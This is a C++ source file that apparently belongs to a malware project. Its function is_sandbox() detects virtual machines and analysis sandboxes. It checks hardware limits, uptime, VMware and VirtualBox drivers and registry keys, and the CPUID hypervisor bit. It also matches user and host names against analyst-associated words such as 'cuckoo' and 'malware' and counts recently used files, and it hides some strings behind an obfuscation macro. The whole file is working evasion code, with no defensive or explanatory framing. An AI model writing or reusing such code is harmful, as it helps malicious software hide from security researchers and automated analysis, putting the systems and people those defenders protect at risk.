#include "sandbox.hpp"
#include "xstr.hpp"
#include <windows.h>
#include <shlobj.h>
#include <filesystem>
#include <intrin.h>
#include <string>

namespace fs = std::filesystem;

bool is_sandbox() {
    SYSTEM_INFO si{}; GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) return true;

    MEMORYSTATUSEX ms{}; ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) return true;

    if (GetTickCount64() < 5ULL * 60 * 1000) return true;

    ULARGE_INTEGER free_b{};
    GetDiskFreeSpaceExA(XS("C:\\").c_str(), nullptr, nullptr, &free_b);
    if (free_b.QuadPart < 50ULL * 1024 * 1024 * 1024) return true;

    const char* vm_files[] = {
        "C:\\windows\\System32\\drivers\\vmmouse.sys",
        "C:\\windows\\System32\\drivers\\vmhgfs.sys",
        "C:\\windows\\System32\\drivers\\vboxguest.sys",
        "C:\\windows\\System32\\drivers\\vboxmouse.sys",
        "C:\\windows\\System32\\drivers\\VBoxWddm.sys",
        "C:\\windows\\System32\\drivers\\vboxsf.sys",
        "C:\\windows\\System32\\drivers\\vboxdrv.sys",
        "C:\\program files\\vmware\\vmware tools\\vmtoolsd.exe",
        nullptr
    };
    for (int i = 0; vm_files[i]; i++)
        if (fs::exists(vm_files[i])) return true;

    int cpuid_res[4] = {};
    __cpuid(cpuid_res, 1);
    if (cpuid_res[2] & (1 << 31)) return true;

    const char* vm_keys[] = {
        "SOFTWARE\\VMware, Inc.\\VMware Tools",
        "SOFTWARE\\Oracle\\VirtualBox Guest Additions",
        "SYSTEM\\ControlSet001\\Services\\VBoxGuest",
        nullptr
    };
    for (int i = 0; vm_keys[i]; i++) {
        HKEY hk;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, vm_keys[i],
                          0, KEY_READ, &hk) == ERROR_SUCCESS) {
            RegCloseKey(hk); return true;
        }
    }

    char user[256] = {}, host[256] = {};
    DWORD sz = sizeof(user); GetUserNameA(user, &sz);
    sz = sizeof(host);       GetComputerNameA(host, &sz);
    std::string u = user, h = host;
    for (auto& c : u) c = tolower(c);
    for (auto& c : h) c = tolower(c);
    const char* bad[] = {
        "sandbox","malware","virus","sample","test",
        "cuckoo","analysis","wilbert","john","user",
        "admin","vmware","vbox","virtual", nullptr
    };
    for (int i = 0; bad[i]; i++)
        if (u.find(bad[i]) != std::string::npos ||
            h.find(bad[i]) != std::string::npos) return true;

    int recent_count = 0;
    char appdata[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
    fs::path recent = fs::path(appdata).parent_path()
                    / XS("Roaming\\Microsoft\\Windows\\Recent");
    if (fs::exists(recent))
        for (auto& e : fs::directory_iterator(recent)) { (void)e; recent_count++; }
    if (recent_count < 10) return true;

    if (GetSystemMetrics(SM_CXSCREEN) < 800 ||
        GetSystemMetrics(SM_CYSCREEN) < 600) return true;

    return false;
}